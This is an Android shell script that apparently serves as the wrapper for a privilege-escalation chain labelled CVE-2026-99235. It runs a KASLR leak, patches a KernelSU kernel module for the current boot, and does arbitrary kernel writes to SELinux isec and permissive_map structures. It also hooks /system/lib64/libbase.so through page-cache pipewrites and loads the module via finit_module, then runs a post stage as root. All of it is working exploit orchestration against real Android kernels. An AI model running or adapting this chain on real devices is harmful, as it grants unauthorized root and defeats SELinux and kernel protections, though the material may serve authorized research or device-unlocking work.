#!/system/bin/sh
# cve99235-run.sh — CVE-2026-99235 chain wrapper (shell side, uid 2000).
#
# The engine is the shell-only Rust harness from CVE-2026-99235: tracefs
# hist field_var_hist UAF -> forged trace_event_file -> tracepoint static
# call write -> cred swap -> finit_module(allow_shell=1).  It restores the
# original creds and SELinux enforcing before exit and parks its payloads;
# it never frees them, so an interrupted run needs a reboot (the engine
# refuses a leftover H2 itself, exit 9).
#
# App-side choices:
#   - the KASLR slide comes from the same 98499 UHID anchor used by the
#     99233 chain (`cve99235-anchor leakkeep`), using the staged token profile;
#   - the manager LKO is carved from the selected manager APK and patched
#     for this boot by ko_patch, at the path the engine opens;
#   - after the module is live, cve99235-post.sh runs as a KSU-domain root
#     child through the su that allow_shell=1 provides.
#
# env from the App (all optional for a manual run):
#   CVE99235_ENGINE CVE99235_ANCHOR CVE99235_MANAGER_KO CVE99235_SYMS
#   CVE99235_KO_PATCH CVE99235_POST CVE99235_KSUD CVE99235_KSU_LIB_DIR
#   CVE99235_PROFILE CVE99235_RELEASE CVE99235_REQUIRE_PROFILE
#   CC99233_PROFILE (default /data/local/tmp/cve99233.profile)
#   CVE99235_SELINUX_HIDE CVE99235_SU_COMPAT CVE99235_KERNEL_UMOUNT
#   CVE99235_ADB_ROOT CVE99235_MANAGER_PKG
D=/data/local/tmp
BIN=${CVE99235_ENGINE:-$D/cve99235}
ANCHOR=${CVE99235_ANCHOR:-$D/cve99235-anchor}
KO_SRC=${CVE99235_MANAGER_KO:-$D/cve99235-manager.ko}
KO_OUT=$D/cve99235-manager-patched.ko
KOPATCH=${CVE99235_KO_PATCH:-$D/cve99235-ko_patch}
SYMS=${CVE99235_SYMS:-$D/cve99235-syms.txt}
PROFILE=${CVE99235_PROFILE-/data/local/tmp/cve99235.profile}
ANCHOR_PROFILE=${CC99233_PROFILE-/data/local/tmp/cve99233.profile}
RELEASE=${CVE99235_RELEASE-$(uname -r)}
POST=${CVE99235_POST:-$D/cve99235-post.sh}
KSUD=${CVE99235_KSUD:-$D/cve99235-ksud}
KSU_LIB_DIR=${CVE99235_KSU_LIB_DIR:-$D/HyperBreak/ksu}
OPTS=$D/cve99235_options
DONE=$D/cve99235.done
RUNLOG=$D/cve99235-run.log
POSTLOG=$D/cve99235-post.log
SELINUX_HIDE=${CVE99235_SELINUX_HIDE:-0}
SU_COMPAT=${CVE99235_SU_COMPAT:-1}
KERNEL_UMOUNT=${CVE99235_KERNEL_UMOUNT:-1}
ADB_ROOT=${CVE99235_ADB_ROOT:-0}
MANAGER_PKG=${CVE99235_MANAGER_PKG:-}

# The engine removes cc_99235/hbv on its normal exit path; this catches an
# aborted run so the next chain starts from an empty synthetic_events.
cleanup_synth() {
  [ -w /sys/kernel/tracing/synthetic_events ] || return 0
  echo '!cc_99235' > /sys/kernel/tracing/synthetic_events 2>/dev/null
  echo '!hbv' > /sys/kernel/tracing/synthetic_events 2>/dev/null
}
trap cleanup_synth EXIT HUP INT TERM

rm -f "$DONE" "$RUNLOG" "$POSTLOG" "$KO_OUT" "$KO_OUT.tmp" \
      "$D/cve99235-anchor.log" "$D/cve99235-ko.log" "$D/cve99235-engine.log"
echo "HB99235_ENFORCE_PRE=$(cat /sys/fs/selinux/enforce 2>/dev/null)"
T0=$(date +%s)
phase() { echo "HB99235_T_$1=$(( $(date +%s) - T0 ))"; }

# Live modules are already proven.  Reuse the post instead of repeating the
# anchor, tracepoint write and finit stages on a live boot.
KSU_LIVE=$(grep -Ec '^(kernelsu|kernelsu_lkm) ' /proc/modules 2>/dev/null)
if [ "$KSU_LIVE" != "0" ]; then
  WARM=1
  echo "HB99235_WARM=1"
  phase warm
fi
if [ "$KSU_LIVE" = "0" ]; then

# 0) Select and require the exact per-release profiles before the anchor or
#    any 99235 mode runs.  g142 alone may use the engine's built-in defaults;
#    g52/g890 must never turn a missing/bad profile into a g142 fallback.
if [ -z "$RELEASE" ]; then
  echo "HB99235_RELEASE=missing"
  echo "HB99235_DONE=0 rc=release_missing"
  exit 1
fi
REQUIRE_PROFILE=${CVE99235_REQUIRE_PROFILE:-0}
case "$RELEASE" in
  *-g52d15df5db87-*|*-g890797cbdad4-*) REQUIRE_PROFILE=1 ;;
  *-g142ddad31e60-*) ;;
  *)
    echo "HB99235_RELEASE=unsupported release=$RELEASE"
    echo "HB99235_DONE=0 rc=release_unsupported"
    exit 1
    ;;
esac
if [ ! -s "$ANCHOR_PROFILE" ]; then
  echo "HB99235_ANCHOR_PROFILE=missing path=$ANCHOR_PROFILE"
  echo "HB99235_DONE=0 rc=anchor_profile_missing"
  exit 1
fi
if [ "$REQUIRE_PROFILE" = "1" ] || [ "${CVE99235_PROFILE+x}" = x ] || [ -s "$PROFILE" ]; then
  if [ ! -s "$PROFILE" ]; then
    echo "HB99235_PROFILE=missing path=$PROFILE"
    echo "HB99235_DONE=0 rc=profile_missing"
    exit 1
  fi
  export CVE99235_PROFILE="$PROFILE"
else
  unset CVE99235_PROFILE
fi
export CVE99235_REQUIRE_PROFILE="$REQUIRE_PROFILE"
export CVE99235_RELEASE="$RELEASE"
export CC99233_PROFILE="$ANCHOR_PROFILE"
export CC99233_RELEASE="$RELEASE"
export CC99233_REQUIRE_PROFILE=1

# 1) KASLR slide: either the App-selected external source (99490+99163,
#    exported as CVE99235_SLIDE) or the 98499 UHID anchor using the staged
#    99233 profile and exact release (read-only, the anchor closes before we
#    continue).  An external slide is trusted only as a value here; the
#    engine still writes with it and the app fail-closed before the run.
if [ -n "${CVE99235_SLIDE:-}" ]; then
  SLIDE=${CVE99235_SLIDE#0x}
  echo "HB99235_ANCHOR_RC=external"
else
  "$ANCHOR" leakkeep > "$D/cve99235-anchor.log" 2>&1
  ARC=$?
  SLIDE=$(sed -n 's/.*slide=0x\([0-9a-f][0-9a-f]*\).*/\1/p' "$D/cve99235-anchor.log" | head -1)
  echo "HB99235_ANCHOR_RC=$ARC"
fi
if [ -z "$SLIDE" ]; then
  echo "HB99235_SLIDE=fail"
  echo "HB99235_DONE=0 rc=anchor_failed enforce=$(cat /sys/fs/selinux/enforce 2>/dev/null)"
  exit 1
fi
echo "HB99235_SLIDE=0x$SLIDE"
phase anchor

# 2) Patch the carved manager LKO for this boot's slide.  Atomic rename: the
#    engine either sees no file (it refuses with exit 70 before any write)
#    or the complete image.
# track_throne 条件 cred：ksu_cred 已初始化时用它（ksu 域可读
# packages.list，管理器 App 才能完成签名识别），为空时退回 init_cred。
TRACK_COND=1
if [ "$MANAGER_PKG" = "dev.maplesu.manager" ] || [ "${CVE99491_FLAVOR:-}" = "maplesu" ]; then TRACK_COND=0; fi
TRACK_THRONE_COND="$TRACK_COND" "$KOPATCH" "$KO_SRC" "$KO_OUT.tmp" "$SYMS" "0x$SLIDE" "$(uname -r)" > "$D/cve99235-ko.log" 2>&1
KRC=$?
if [ "$KRC" -eq 0 ] && ! grep -Eq '^PATCHED=[0-9]+ MISSING=0 ' "$D/cve99235-ko.log" 2>/dev/null; then
  KRC=1
fi
if [ "$KRC" -eq 0 ] && [ -s "$KO_OUT.tmp" ]; then
  mv -f "$KO_OUT.tmp" "$KO_OUT"
else
  rm -f "$KO_OUT.tmp"
  KRC=1
fi
tail -3 "$D/cve99235-ko.log"
echo "HB99235_KO_PATCH_RC=$KRC"
phase ko
if [ "$KRC" -ne 0 ]; then
  echo "HB99235_DONE=0 rc=ko_patch_failed enforce=$(cat /sys/fs/selinux/enforce 2>/dev/null)"
  exit 1
fi

# 2.5) Gate methods (isec / permissive_map; 2026-11-30): the 99233 payload
#      provides the hb.cmd read service and the finit_module(hb2.ko) gate;
#      the 99235 w8 primitive (CVE99235_MODE=w8) does the 8-byte writes at
#      the probed isec / permissive_map targets.  No selinux_state write,
#      enforcing stays 1.  The shared tail (safety net/post/done/su) runs
#      for every method; the native engine call is skipped below.
METHOD=${CVE99235_METHOD:-native}
DELIVER=${CVE99235_DELIVER:-$D/cve99235-anchor}
PAYLOAD=${CVE99235_PAYLOAD:-$D/cve99235-payload.hex}
LIB=/system/lib64/libbase.so
ROOT=/sdcard/cccodroid
GATE_OK=0
GATE_RESTORED=0
LOADR=""
SKIP_NATIVE=0
GW8() { # T OFF V tag   (empty OFF = write at T itself)
  if [ -n "$2" ]; then
    CVE99235_MODE=w8 CVE99235_W8_T=$1 CVE99235_W8_OFF=$2 CVE99235_W8_V=$3 \
      /system/bin/timeout 240 "$BIN" "0x$SLIDE" > "$D/cve99235-w8.log" 2>&1
  else
    CVE99235_MODE=w8 CVE99235_W8_T=$1 CVE99235_W8_V=$3 \
      /system/bin/timeout 240 "$BIN" "0x$SLIDE" > "$D/cve99235-w8.log" 2>&1
  fi
  R=$?
  tail -2 "$D/cve99235-w8.log"
  if [ "$R" -eq 0 ] && grep -q '^W8=ok' "$D/cve99235-w8.log"; then
    echo "HB99235_W8_$4=ok"; return 0
  fi
  echo "HB99235_W8_$4=fail"; return 1
}
GATE_WOBBLE() { setprop security.perf_harden 1; sleep 0.05; setprop security.perf_harden 0; }
GATE_CLEAR_KP() {
  rm -f "$ROOT/hb.go"
  printf '\n' > "$ROOT/hb.cmd" 2>/dev/null
  GATE_WOBBLE
  sleep 0.15
  rm -f "$ROOT/hb.cmd"
  echo "HB99235_GATE_KPROBE_LEFT=$(wc -c < /sys/kernel/tracing/kprobe_events 2>/dev/null)"
}
GATE_RESTORE() {
  [ "$GATE_RESTORED" = 1 ] && return 0
  GATE_RESTORED=1
  GATE_CLEAR_KP
  CC99233_PW_FILE=$LIB CC99233_PW_OFF=0x1790c CC99233_PW_DATA=ff4301d1 "$DELIVER" pipewrite >> "$RUNLOG" 2>&1
  CC99233_PW_FILE=$LIB CC99233_PW_OFF=0x2e8b0 CC99233_PW_DATA="$(printf '00%.0s' $(seq 1 1859))" "$DELIVER" pipewrite >> "$RUNLOG" 2>&1
  # 回读页缓存确认恢复：hook 未回而 cave 已归零会让 init 下一次
  # GetProperty 跳进零字节。dd 读文件就是读同一份页缓存。
  HR=$(dd if=$LIB bs=1 skip=96524 count=4 2>/dev/null | od -An -tx1 | tr -d ' \n')
  CZ=$(dd if=$LIB bs=1 skip=190640 count=16 2>/dev/null | od -An -tx1 | tr -d ' \n')
  if [ "$HR" != "ff4301d1" ] || [ "$CZ" != "00000000000000000000000000000000" ]; then
    echo "HB99235_GATE_RESTORE_RETRY=1 hook=$HR cave=$CZ"
    if [ "$HR" != "ff4301d1" ]; then
      CC99233_PW_FILE=$LIB CC99233_PW_OFF=0x1790c CC99233_PW_DATA=ff4301d1 "$DELIVER" pipewrite >> "$RUNLOG" 2>&1
    fi
    if [ "$CZ" != "00000000000000000000000000000000" ]; then
      CC99233_PW_FILE=$LIB CC99233_PW_OFF=0x2e8b0 CC99233_PW_DATA="$(printf '00%.0s' $(seq 1 1859))" "$DELIVER" pipewrite >> "$RUNLOG" 2>&1
    fi
    HR=$(dd if=$LIB bs=1 skip=96524 count=4 2>/dev/null | od -An -tx1 | tr -d ' \n')
    CZ=$(dd if=$LIB bs=1 skip=190640 count=16 2>/dev/null | od -An -tx1 | tr -d ' \n')
  fi
  echo "HB99235_GATE_RESTORE_HOOK=$HR"
  [ "$HR" = "ff4301d1" ] || echo "HB99235_REBOOT_REQUIRED=1"
  # 引擎中断可能留下 cc_99235/hbv synthetic events；原 cleanup_synth trap
  # 在 gate 段被 GATE_RESTORE 取代，这里补上。
  cleanup_synth
  rm -f "$ROOT/hb.go" "$ROOT/hb.cmd" "$ROOT/hb.rc" "$ROOT/hb.loaded" "$ROOT/hb.copy" 2>/dev/null
  rm -f /data/local/tmp/permnode 2>/dev/null
  echo "HB99235_GATE_RESTORE=end"
}
GATE_LOAD() {
  rm -f "$ROOT/hb.cmd" "$ROOT/hb.rc" "$ROOT/hb.loaded" "$ROOT/hb.copy"
  touch "$ROOT/hb.go"
  GATE_WOBBLE
  # KSU late-load 要跑 apply_kernelsu_rules，实测可能超过 2 秒；有界等 12 秒。
  RC=""; i=0
  while [ "$i" -lt 600 ]; do
    sleep 0.02
    if [ -e "$ROOT/hb.rc" ]; then RC=$(od -An -tx1 "$ROOT/hb.rc" | tr -d ' \n'); break; fi
    i=$((i+1))
  done
  rm -f "$ROOT/hb.go"
  case "$RC" in
    00000000) LOADR=loaded; echo "HB99235_GATE_LOAD=loaded"; return 0 ;;
    efffffff) LOADR=eexist; echo "HB99235_GATE_LOAD=eexist"; return 0 ;;
    *) LOADR=fail; echo "HB99235_GATE_LOAD=fail rc=${RC:-timeout}"; return 1 ;;
  esac
}
if [ "$METHOD" != "native" ]; then
  # 门方式全程保持 enforcing；已 permissive 的 boot 上，SID 重触发会直接
  # 放行加载，门写就失去意义了。先 fail-closed，不装 payload。
  ENF_G=$(cat /sys/fs/selinux/enforce 2>/dev/null)
  if [ "$ENF_G" != "1" ]; then
    echo "HB99235_GATE=fail(enforcing=$ENF_G)"
    echo "HB99235_DONE=0 rc=not_enforcing enforce=$ENF_G"
    exit 1
  fi
  trap GATE_RESTORE EXIT HUP INT TERM
  if [ ! -s "$PAYLOAD" ]; then
    echo "HB99235_GATE=fail(payload)"; GATE_RESTORE; echo "HB99235_DONE=0 rc=payload_missing"; exit 1
  fi
  cp "$KO_OUT" "$ROOT/hb.ko" || { echo "HB99235_GATE=fail(stage)"; exit 1; }
  rm -f "$ROOT/hb.go" "$ROOT/hb.cmd" "$ROOT/hb.rc" "$ROOT/hb.loaded" "$ROOT/hb.copy"
  CC99233_PW_FILE=$LIB CC99233_PW_OFF=0x2e8b0 CC99233_PW_DATA="$(cat "$PAYLOAD")" "$DELIVER" pipewrite >> "$RUNLOG" 2>&1
  CC99233_PW_FILE=$LIB CC99233_PW_OFF=0x1790c CC99233_PW_DATA=e95b0014 "$DELIVER" pipewrite >> "$RUNLOG" 2>&1
  HOOK_NOW=$(dd if=$LIB bs=1 skip=96524 count=4 2>/dev/null | od -An -tx1 | tr -d ' \n')
  echo "HB99235_GATE_HOOK=$HOOK_NOW"
  if [ "$HOOK_NOW" != "e95b0014" ]; then
    echo "HB99235_GATE=fail(hook)"; GATE_RESTORE; echo "HB99235_DONE=0 rc=hook"; exit 1
  fi
  # 探针的 hkm 记录里可能有内核伪文件（ino 很小、sid=3）：每次删 hb2.ko
  # 重探，要求探到的 ino == stat(hb2.ko)，最多 4 次（与 53361 isec 同闸门）。
  probe_norm() {
    v=${1#0x}
    v=$(printf '%s' "$v" | sed 's/^0*//')
    [ -z "$v" ] && v=0
    printf '%s' "$v"
  }
  PROBE_OK=0
  PT=0
  while [ "$PT" -lt 4 ] && [ "$PROBE_OK" = 0 ]; do
    PT=$((PT+1))
    rm -f "$ROOT/hb2.ko"
    POUT=$(CC99233_ILISEC=probe "$DELIVER" ilisec 2>>"$RUNLOG")
    echo "$POUT" | grep '^ILISEC' | tail -3
    ISEC=$(echo "$POUT" | sed -n 's/^ILISEC=probe-ok ISEC=\(0x[0-9a-f]*\) W=.*/\1/p' | tail -1)
    W=$(echo "$POUT" | sed -n 's/^ILISEC=probe-ok ISEC=0x[0-9a-f]* W=\(0x[0-9a-f]*\) SID=.*/\1/p' | tail -1)
    SID=$(echo "$POUT" | sed -n 's/^ILISEC=probe-ok ISEC=0x[0-9a-f]* W=0x[0-9a-f]* SID=\(0x[0-9a-f]*\).*/\1/p' | tail -1)
    HINO=$(echo "$POUT" | sed -n 's/^ILISEC_HBKO .*ino=\(0x[0-9a-f]*\).*/\1/p' | tail -1)
    echo "$POUT" | grep -q '^ILISEC=probe-ok' || { echo "HB99235_GATE_PROBE_FAIL try=$PT"; continue; }
    case "$ISEC" in 0x*) ;; *) echo "HB99235_GATE_PROBE_PARSE try=$PT"; continue ;; esac
    [ "$SID" = "0x4a" ] || { echo "HB99235_GATE_SAMPLE_SID_NOT_4A sid=$SID try=$PT"; continue; }
    I2=$(stat -c %i "$ROOT/hb2.ko" 2>/dev/null)
    case "$I2" in ''|*[!0-9]*) echo "HB99235_GATE_STAT_FAIL try=$PT"; continue ;; esac
    H2H=$(printf '0x%x' "$I2")
    echo "HB99235_GATE_PROBE_TRY=$PT ino=$HINO hb2=$H2H w=$W"
    [ "$(probe_norm "$HINO")" = "$(probe_norm "$H2H")" ] || { echo "HB99235_GATE_INO_NOT_HB2 try=$PT"; continue; }
    PROBE_OK=1
  done
  if [ "$PROBE_OK" != 1 ]; then
    echo "HB99235_GATE=fail(probe_ino)"; GATE_RESTORE; echo "HB99235_DONE=0 rc=probe_ino"; exit 1
  fi
  rm -f "$ROOT/hb.go" "$ROOT/hb.copy"
  echo "HB99235_GATE_PROBE=ok ISEC=$ISEC W=$W SID=$SID ino=$HINO"
  if [ "$METHOD" = "isec" ]; then
    PV=$(CC99233_ILISEC=pw CC99233_IL_PV_ONLY=1 CC99233_IL_ISEC=$ISEC CC99233_IL_W=$W CC99233_IL_SID=$SID "$DELIVER" ilisec 2>>"$RUNLOG")
    echo "$PV" | grep -E '^ILISEC' | tail -2
    V0=$(echo "$PV" | sed -n 's/^ILISEC_PV va=0x[0-9a-f]* isec=0x[0-9a-f]* w=0x[0-9a-f]* sid=0x[0-9a-f]* v0=\(0x[0-9a-f]*\)$/\1/p' | tail -1)
    if ! echo "$PV" | grep -q 'ILISEC=pv-ok' || [ -z "$V0" ]; then
      echo "HB99235_ISEC=fail(pv)"; GATE_RESTORE; echo "HB99235_DONE=0 rc=pv"; exit 1
    fi
    echo "HB99235_ISEC_PV=ok v0=$V0"
    GW8 "$ISEC" 0x1c "$V0" WRITE || { echo "HB99235_ISEC=fail(write)"; GATE_RESTORE; echo "HB99235_DONE=0 rc=w8"; exit 1; }
    GATE_LOAD || { echo "HB99235_ISEC=fail(load)"; GATE_RESTORE; echo "HB99235_DONE=0 rc=load"; exit 1; }
    GW8 "$ISEC" 0x1c "$W" RESTORE || { echo "HB99235_ISEC=fail(restore)"; GATE_RESTORE; echo "HB99235_DONE=0 rc=restore"; exit 1; }
    echo "HB99235_ISEC=ok"
    echo "HB99235_MODULE=$LOADR"
    GATE_OK=1
  elif [ "$METHOD" = "perm" ]; then
    HBSID="0x$(echo "${W#0x}" | awk '{n=length($0); print (n>8? substr($0,n-7): $0)}')"
    echo "HB99235_PERM=start ssid=0x56 tsid=$HBSID tclass=0x4"
    CHK() { CC99233_PERM=check CC99233_PERM_SSID=0x56 CC99233_PERM_TSID=$HBSID CC99233_PERM_TCLASS=0x4 "$DELIVER" perm 2>>"$RUNLOG"; }
    SIDOK=0; RD=0; OUT=""
    while [ $RD -lt 4 ] && [ "$SIDOK" = 0 ]; do
      RD=$((RD+1)); OUT=$(CHK)
      case "$OUT" in *"PERM=check-hit"*) SIDOK=1 ;; esac
      [ "$SIDOK" = 1 ] && break
      rm -f "$ROOT/hb.cmd" "$ROOT/hb.rc" "$ROOT/hb.loaded" "$ROOT/hb.copy"
      touch "$ROOT/hb.go"; GATE_WOBBLE; sleep 0.5; rm -f "$ROOT/hb.go"; sleep 0.3
    done
    echo "$OUT" | grep -E '^PERM=' | tail -2
    if [ "$SIDOK" != 1 ]; then
      echo "HB99235_PERM=fail(sidcheck)"; GATE_RESTORE; echo "HB99235_DONE=0 rc=sidcheck"; exit 1
    fi
    # check-hit 的命中条件就是 ssid==查询值（0x56=init），别从 PERM_NODE
    # 桶链最后一行取 ssid：同桶还有其它节点，最后一行不一定是命中节点。
    REAL=0x56
    echo "HB99235_PERM_SIDCHECK=ok ssid=$REAL"
    i=0; EV=0; M1=0
    while [ $i -lt 18 ]; do
      i=$((i+1)); O=$(CHK)
      case "$O" in
        *"PERM=check-miss"*) if [ "$M1" = 1 ]; then EV=1; break; fi; M1=1 ;;
        *"PERM=check-hit"*) M1=0 ;;
      esac
      sleep 2
    done
    if [ "$EV" != 1 ]; then
      echo "HB99235_PERM=fail(evict)"; GATE_RESTORE; echo "HB99235_DONE=0 rc=evict"; exit 1
    fi
    TOUT=$(CC99233_PERM=type CC99233_PERM_SID=$REAL "$DELIVER" perm 2>>"$RUNLOG")
    TYPE=$(echo "$TOUT" | sed -n 's/.*PERM=type-ok TYPE=\(0x[0-9a-f]*\).*/\1/p' | tail -1)
    case "$TYPE" in 0x*) ;; *) echo "HB99235_PERM=fail(type)"; GATE_RESTORE; echo "HB99235_DONE=0 rc=type"; exit 1 ;; esac
    M=$(CC99233_PERM=make CC99233_PERM_TYPE=$TYPE "$DELIVER" perm 2>>"$RUNLOG")
    echo "$M" | tail -4
    FAKE=$(echo "$M" | sed -n 's/.*PERM_FAKE .* va=\(0x[0-9a-f]*\).*/\1/p' | tail -1)
    ORIG=$(echo "$M" | sed -n 's/.*PERM_FAKE .* next=\(0x[0-9a-f]*\).*/\1/p' | tail -1)
    MAPVA=$(echo "$M" | sed -n 's/.*PERM_MAP va=\(0x[0-9a-f]*\).*/\1/p' | tail -1)
    MAPNODE=$(echo "$M" | sed -n 's/.*PERM_MAP .* node=\(0x[0-9a-f]*\).*/\1/p' | tail -1)
    HIGHNEW=$(echo "$M" | sed -n 's/^PERM_HIGH=\(0x[0-9a-f]*\).*/\1/p' | tail -1)
    BAD=0
    case "$FAKE" in 0x*) ;; *) BAD=1 ;; esac
    case "$ORIG" in 0x*) ;; *) BAD=1 ;; esac
    case "$MAPVA" in 0x*) ;; *) BAD=1 ;; esac
    case "$MAPNODE" in 0x*) ;; *) BAD=1 ;; esac
    echo "$M" | grep -q 'PERM=make-ok' || BAD=1
    if [ "$BAD" = 1 ]; then
      echo "HB99235_PERM=fail(make) fake=${FAKE:-none} orig=${ORIG:-none} mapva=${MAPVA:-none} node=${MAPNODE:-none}"
      GATE_RESTORE; echo "HB99235_DONE=0 rc=make"; exit 1
    fi
    echo "HB99235_PERM_MAP=$MAPVA FAKE=$FAKE ORIG=$ORIG NODE=$MAPNODE"
    if [ "$MAPNODE" = "0x0" ]; then
      # 空 permissive_map（干净 boot）：假节点是链上唯一节点（next=0），
      # highbit 必须先抬到该 type 所在 384-bit 块的末端，否则
      # ebitmap_get_bit() 直接返回 0。head 为 0 时写 highbit 不生效；
      # 恢复时先清 head 再清 highbit，查找不会走到假节点。
      case "$HIGHNEW" in 0x*) ;; *) echo "HB99235_PERM=fail(high)"; GATE_RESTORE; echo "HB99235_DONE=0 rc=high"; exit 1 ;; esac
      echo "HB99235_PERM_EMPTY=1 HIGH=$HIGHNEW"
      GW8 "$MAPVA" 0x8 "$HIGHNEW" SET || { echo "HB99235_PERM=fail(sethi)"; echo "HB99235_REBOOT_REQUIRED=1"; GATE_RESTORE; echo "HB99235_DONE=0 rc=w8sethi"; exit 1; }
      GW8 "$MAPVA" "" "$FAKE" SET || { echo "HB99235_PERM=fail(set)"; GATE_RESTORE; echo "HB99235_DONE=0 rc=w8set"; exit 1; }
      GATE_LOAD || { echo "HB99235_PERM=fail(load)"; GATE_RESTORE; echo "HB99235_DONE=0 rc=load"; exit 1; }
      GW8 "$MAPVA" "" 0x0 CLEAR || { echo "HB99235_PERM=fail(clearhead)"; echo "HB99235_REBOOT_REQUIRED=1"; GATE_RESTORE; echo "HB99235_DONE=0 rc=w8clearhead"; exit 1; }
      GW8 "$MAPVA" 0x8 0x0 CLEAR || { echo "HB99235_PERM=fail(clearhi)"; echo "HB99235_REBOOT_REQUIRED=1"; GATE_RESTORE; echo "HB99235_DONE=0 rc=w8clearhi"; exit 1; }
    else
      GW8 "$MAPVA" "" "$FAKE" SET || { echo "HB99235_PERM=fail(set)"; GATE_RESTORE; echo "HB99235_DONE=0 rc=w8set"; exit 1; }
      GATE_LOAD || { echo "HB99235_PERM=fail(load)"; GATE_RESTORE; echo "HB99235_DONE=0 rc=load"; exit 1; }
      GW8 "$MAPVA" "" "$ORIG" CLEAR || { echo "HB99235_PERM=fail(clear)"; echo "HB99235_REBOOT_REQUIRED=1"; GATE_RESTORE; echo "HB99235_DONE=0 rc=clear"; exit 1; }
    fi
    i=0; AW=0
    while [ $i -lt 8 ]; do
      i=$((i+1)); O=$(CHK)
      case "$O" in *"PERM=check-miss"*) AW=1; break ;; esac
      sleep 2
    done
    echo "HB99235_PERM_ALLOW_EVICT=$([ "$AW" = 1 ] && echo yes || echo no)"
    echo "HB99235_PERM=ok"
    echo "HB99235_MODULE=$LOADR"
    GATE_OK=1
  else
    echo "HB99235_GATE=fail(unknown-method:$METHOD)"
    exit 1
  fi
  GATE_RESTORE
  trap cleanup_synth EXIT HUP INT TERM
  phase gate
  SKIP_NATIVE=1
fi

# 3) The native chain (METHOD=native only).  Exit 64 = finit_module returned
#    0; 64+errno otherwise (17=EEXIST when KernelSU is already live); 70 =
#    KO missing; 9 = a leftover H2 from an interrupted run (needs a reboot).
if [ "$SKIP_NATIVE" != "1" ]; then
  CVE99235_KO="$KO_OUT" "$BIN" "0x$SLIDE" > "$D/cve99235-engine.log" 2>&1
  ERC=$?
  tail -20 "$D/cve99235-engine.log"
  echo "HB99235_ENGINE_RC=$ERC"
  if grep -q '^finit_module=0 ' "$D/cve99235-engine.log" 2>/dev/null; then
    echo "HB99235_MODULE=loaded"
  elif grep -q 'errno=17' "$D/cve99235-engine.log" 2>/dev/null; then
    echo "HB99235_MODULE=eexist"
  else
    echo "HB99235_MODULE=fail"
  fi
  if [ "$ERC" -eq 9 ]; then
    echo "HB99235_H2_LEFTOVER=1"
  fi
fi
phase engine

# 4) Safety net: an engine killed after the enforcing write must not leave
#    the device permissive.  The engine restores enforcing itself; this only
#    fires if that was skipped.
ENF=$(cat /sys/fs/selinux/enforce 2>/dev/null)
if [ "$ENF" != "1" ]; then
  for SU in /system/bin/su /data/adb/ksu/bin/su; do
    [ -x "$SU" ] || continue
    "$SU" -c 'printf 1 > /sys/fs/selinux/enforce' >/dev/null 2>&1 && break
  done
  echo "HB99235_ENFORCE_SAFETY=$(cat /sys/fs/selinux/enforce 2>/dev/null)"
fi

fi # KSU_LIVE=0

# 5) Userspace stage through the su that allow_shell=1 provides.
WARM=${WARM:-0}
if [ "$SKIP_NATIVE" = "1" ]; then
  case "$LOADR" in eexist*) WARM=1 ;; esac
  [ "$(grep -Ec '^(kernelsu|kernelsu_lkm) ' /proc/modules 2>/dev/null)" -ge 1 ] && WARM=1
else
  [ "$ERC" -eq 81 ] && WARM=1
fi
{
  echo "ALLOW_SHELL=1"
  echo "SELINUX_HIDE=$SELINUX_HIDE"
  echo "SU_COMPAT=$SU_COMPAT"
  echo "KERNEL_UMOUNT=$KERNEL_UMOUNT"
  echo "ADB_ROOT=$ADB_ROOT"
  echo "MANAGER_PKG=$MANAGER_PKG"
  echo "KSUD_SRC=$KSUD"
  echo "KSU_LIB_DIR=$KSU_LIB_DIR"
  echo "WARM=$WARM"
  echo "LOG=$POSTLOG"
  echo "DONE=$DONE"
} > "$OPTS"
SU_BIN=""
for SU in /system/bin/su /data/adb/ksu/bin/su; do
  [ -x "$SU" ] || continue
  if "$SU" -c 'true' >/dev/null 2>&1; then
    SU_BIN="$SU"
    break
  fi
done
if [ -n "$SU_BIN" ]; then
  /system/bin/timeout 180 "$SU_BIN" -c "sh '$POST'"
  echo "HB99235_POST_RC=$?"
  tail -30 "$POSTLOG" 2>/dev/null
else
  echo "HB99235_POST_RC=no_su"
fi
phase post

# 6) Done marker (the post writes it from its EXIT trap).
if [ -f "$DONE" ]; then
  cat "$DONE"
else
  echo "HB99235_DONE=0 rc=post_missing enforce=$(cat /sys/fs/selinux/enforce 2>/dev/null)"
fi

# 7) su reachability from the shell (allow_shell=1 is the engine's param).
if [ -n "$SU_BIN" ]; then
  SUD=$(/system/bin/timeout 20 "$SU_BIN" -c id 2>&1)
  case "$SUD" in
    *"uid=0"*) echo "HB99235_SU=ok" ;;
    *) echo "HB99235_SU=fail" ;;
  esac
else
  echo "HB99235_SU=fail"
fi
phase total

# Gate methods: exit 0 only when the gate flow completed and enforcing is 1.
if [ "$SKIP_NATIVE" = "1" ]; then
  if [ "$GATE_OK" = 1 ] && [ "$(cat /sys/fs/selinux/enforce 2>/dev/null)" = "1" ]; then
    exit 0
  fi
  exit 1
fi
